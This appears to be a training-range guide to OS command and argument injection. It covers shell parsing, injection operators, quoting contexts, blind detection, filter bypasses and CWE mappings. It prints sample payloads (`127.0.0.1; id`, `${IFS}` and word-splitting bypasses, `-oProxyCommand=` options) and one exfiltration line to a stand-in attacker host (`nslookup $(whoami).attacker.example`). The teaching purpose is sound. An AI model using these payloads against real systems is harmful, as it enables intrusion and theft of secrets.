# OS command injection fundamentals

This guide explains the mechanics behind every lab in the range: how a shell turns a string into
processes, why concatenating input into that string is dangerous, how the injection classes differ, and how
the CWE taxonomy describes them.

## 1. How a command line becomes processes

Application code reaches the operating system in one of two ways:

| API style | Examples | Who parses the command line |
|---|---|---|
| **Through a shell** | `system()`, `popen()`, Python `subprocess.run(cmd, shell=True)` / `os.system`, PHP `shell_exec`/`exec`/backticks, Node `child_process.exec`, Java `Runtime.exec(new String[]{"sh","-c",cmd})` | `/bin/sh -c "<string>"` (POSIX) or `cmd.exe /c "<string>"` (Windows) |
| **Directly** | `execve()`, Python `subprocess.run([...])`, Node `execFile`/`spawn` without `shell`, Java `ProcessBuilder(list)` | nobody: the program receives the argument vector as given |

When a shell is involved, the **shell grammar** applies to the whole string. A POSIX shell reads it roughly
like this:

1. **Tokenise** into words and operators. Operators include `;`, `&`, `&&`, `||`, `|`, `(`, `)`, newline,
   and the redirections `<`, `>`, `>>`, `2>&1`, `<<`.
2. **Expand** each word: parameter expansion (`$VAR`, `${VAR}`), command substitution (`$(…)`, `` `…` ``),
   arithmetic (`$((…))`), then **field splitting** on `$IFS`, **pathname expansion** (`*`, `?`, `[…]`), and
   finally **quote removal**.
3. **Execute** each simple command, wiring up pipes and redirections, in the order the operators define.

Every one of those steps acts on characters that came from the user if the application concatenated
them into the string. That is OS command injection (**CWE-78**).

## 2. The injection toolbox (POSIX shells)

| Goal | Syntax | Example appended to a host name |
|---|---|---|
| Run a second command | `;` or newline | `127.0.0.1; id` · `127.0.0.1%0aid` |
| Run if the first succeeds / fails | `&&` / <code>&#124;&#124;</code> | `127.0.0.1 && id` · <code>bad &#124;&#124; id</code> |
| Run in the background | `&` | `127.0.0.1 & id` |
| Pipe | <code>&#124;</code> | <code>127.0.0.1 &#124; id</code> |
| Substitute output into the command | `$(…)`, `` `…` `` | `$(id)` · `` `id` `` |
| Redirect output to a file | `>`, `>>` | `127.0.0.1; id > /tmp/x` |
| Neutralise the rest of the line | `#` (comment, at the start of a word) | `127.0.0.1; id #` |
| Whitespace without a space | `${IFS}`, tab, `{a,b}` (Bash only) | `id${IFS}-u` |

### Quoting contexts

Where the input lands changes what you need:

| Context in the command | Breaking out | Still active without breaking out |
|---|---|---|
| unquoted: `ping {x}` | not needed | everything |
| double quotes: `nslookup "{x}"` | `"` | `$(…)`, `` `…` ``, `$VAR`, `\` escapes (Lab 2, Lab 5) |
| single quotes: `--title '{x}'` | `'` | nothing (Lab 4, Lab 8) |
| `$'…'` (Bash, BusyBox ash) | `'` | backslash escapes |

Inside single quotes nothing is special, so the only move is to close the quote with `'`. That is why
`shlex.quote()` (which uses single quotes and escapes embedded `'` as `'"'"'`) is the correct way to
quote a value for a POSIX shell, if a shell is unavoidable.

## 3. Detecting injection

### Visible output (Labs 1, 2, 12; API labs 14, 17, 23, 31, 39, 50, 59)

The application returns the command's output. Inject a harmless command (`id`, `whoami`, `echo
marker-$((6*7))`) and look for its result. Arithmetic expansion is a good probe: `42` can only appear
if a shell evaluated `$((6*7))`.

### Blind injection (Labs 3, 4, 9, 10; API labs 22, 26, 30, 34, 40, 45, 53, 55)

The command runs but its output never comes back. Useful signals:

* **Time:** `sleep 5`, or `ping -c 6 127.0.0.1` where `sleep` is missing. Compare against a baseline and repeat
  with a different duration to rule out noise. In the range every command is killed after a bounded timeout
  (10 s for most operations, 30 s at most), so delays are capped.
* **Boolean / exit status:** when the application reflects success or failure (*Reachable*, *Succeeded*),
  `cond && true || false` turns any condition into one bit: `test -f /etc/passwd`, `[ "$(id -u)" = 0 ]`,
  `grep -q x file`.
* **Output redirection:** write output somewhere the application later serves (Lab 4; API labs 15, 24, 32, 47,
  60): a report archive, an upload folder, a static directory, a log the UI displays.
* **Out-of-band:** DNS or HTTP callbacks (`nslookup $(whoami).attacker.example`). **Not available in this
  range on purpose**, because workers have no external network and no external DNS. In real assessments this is
  often the most reliable channel.
* **Asynchronous / conditional:** when execution happens in a background job (Lab 9), the signal shows up
  later in job state or duration. With only one bit per request, a script reads a secret character by
  character (API labs 40, 45, 53, 55). Keep the original command line valid, or the job status gives you away.

## 4. Argument injection is different (Labs 6, 7; API labs 18, 28, 36, 41, 46, 52, 58)

When an application calls a program **without a shell**, `;`, `|`, `$(…)` and quotes are plain characters
in an argument. The attack surface moves to the program's own option parser:

* A value that starts with `-` can become an **option**: `tar` file names `--checkpoint-action=exec=…`,
  an `ssh` host `-oProxyCommand=…`, a `git` URL `--upload-pack=…`, a `curl` URL `-o/var/www/x`, a `zip`
  output name `-TT=…`.
* If the code builds an argument vector by **splitting a string** (`cmd.split()`, Java
  `Runtime.exec(String)`), whitespace in the input creates **new arguments** (argument boundary
  manipulation).
* A denylist of option names misses the forms a parser also accepts: GNU long options can be abbreviated
  (`--to-comm=` for `--to-command=`, Lab 41), and short options take attached values (`-fconf/resolver.tsig`
  is `-f conf/resolver.tsig`, Lab 58).

This is **CWE-88** (argument injection). Many dangerous options ultimately start a shell themselves (zip's
`-TT` uses `system()`, tar's `exec=` uses `/bin/sh -c`, ssh's ProxyCommand uses the user's shell), so the
impact is the same as CWE-78.

Defences: build the vector element by element, put `--` before positional arguments, prefix relative
names with `./`, allowlist values, and prefer native libraries.

## 5. Second-order injection (Labs 8, 9; API labs 21, 27, 35, 38, 43, 48, 54, 62)

Input is stored safely in one request and used unsafely in a later one, often by a different component
(a scheduler, a report job, a maintenance script). Typical sources are saved filters, job definitions,
templates, display names, hostnames in an inventory and file names. Two mistakes make it possible:

1. **Validation at input time for a different purpose** ("it is a valid regex", "it starts like a host
   name"), and
2. **Trusting stored data** at the point of use.

Validate and encode **where the data is used**, for that sink's grammar.

## 6. Filters and why they fail

| Filter | Bypass seen in the range |
|---|---|
| Block <code>; &amp; &#124;</code> | `$(…)` inside double quotes (Lab 2); newline (Lab 11) |
| Block `$` and backticks | close the single quote and use `;` and `>` (Lab 4) |
| Block whitespace | `${IFS}` (Labs 11, 12), Bash brace expansion `{cmd,arg}` (Lab 10) |
| Block words (`cat`, `env`, …) | quote removal `pr''intenv`, backslashes `e\nv`, globbing `/usr/bin/print?nv` (Lab 12) |
| Block `;` and <code>&#124;</code> on Windows | cmd.exe uses `&` (Lab 13) |
| Unanchored regex | everything after the matching prefix (Lab 9) |
| Rules that run before the input is normalised | full-width `；` and letters that NFKC turns into ASCII afterwards (Lab 39) |
| Character filter on the raw XML body | CDATA sections, comments and `&gt;`, which the parser resolves after the filter (Lab 47) |
| A rule bound to one namespace prefix | the same element under another prefix or a default namespace (Lab 50) |
| Checks on the text as typed | escapes decoded later: dash's `echo` turns `\n` into a line break (Lab 49), bash prompt expansion turns `\044` into `$` (Lab 44), `printf %b` decodes octal escapes (Lab 61) |
| Option-name denylist | abbreviated long options (Lab 41), attached short-option values (Lab 58) |

A denylist must model the full grammar of the shell that will actually run the command, on every
platform, including future versions. An allowlist only has to describe valid input. That is why every
secure implementation here uses allowlists **and** removes the shell.

## 7. CWE mapping

| CWE | Name | Where it applies |
|---|---|---|
| **CWE-78** | Improper Neutralization of Special Elements used in an OS Command ("OS Command Injection") | primary classification of every lab: user input changes which OS commands run |
| **CWE-77** | Improper Neutralization of Special Elements used in a Command ("Command Injection") | parent of CWE-78; tagged where an explicit neutralisation step (denylist, quoting, filter) exists and fails: Labs 2, 10, 11, 12, 13, 43, 59, 61 |
| **CWE-88** | Improper Neutralization of Argument Delimiters in a Command ("Argument Injection") | Labs 6, 7, 18, 28, 36, 41, 46, 52, 53, 58: no shell at the application level, the flaw is in argument construction |
| CWE-526 | Cleartext Storage of Sensitive Information in an Environment Variable | Labs 12 and 37: a token leaked through a process environment |

Each lab's manifest lists its other related CWEs (for example CWE-73, CWE-184 and CWE-209).

## 8. Impact

Code execution as the service account typically leads to: reading configuration and secrets (Labs 2 and 12
show this, and most Very Hard and Insane labs end with a signing key read from the worker), tampering with files the application serves (Lab 4), pivoting to internal systems the server
can reach, persistence through scheduled jobs, and denial of service. Least privilege, network
segmentation and read-only filesystems limit the blast radius. They are not fixes, but they are why the
range's workers are built the way they are.

Continue with [linux-shell-behavior.md](linux-shell-behavior.md), [windows-command-injection.md](windows-command-injection.md)
and [remediation.md](remediation.md).
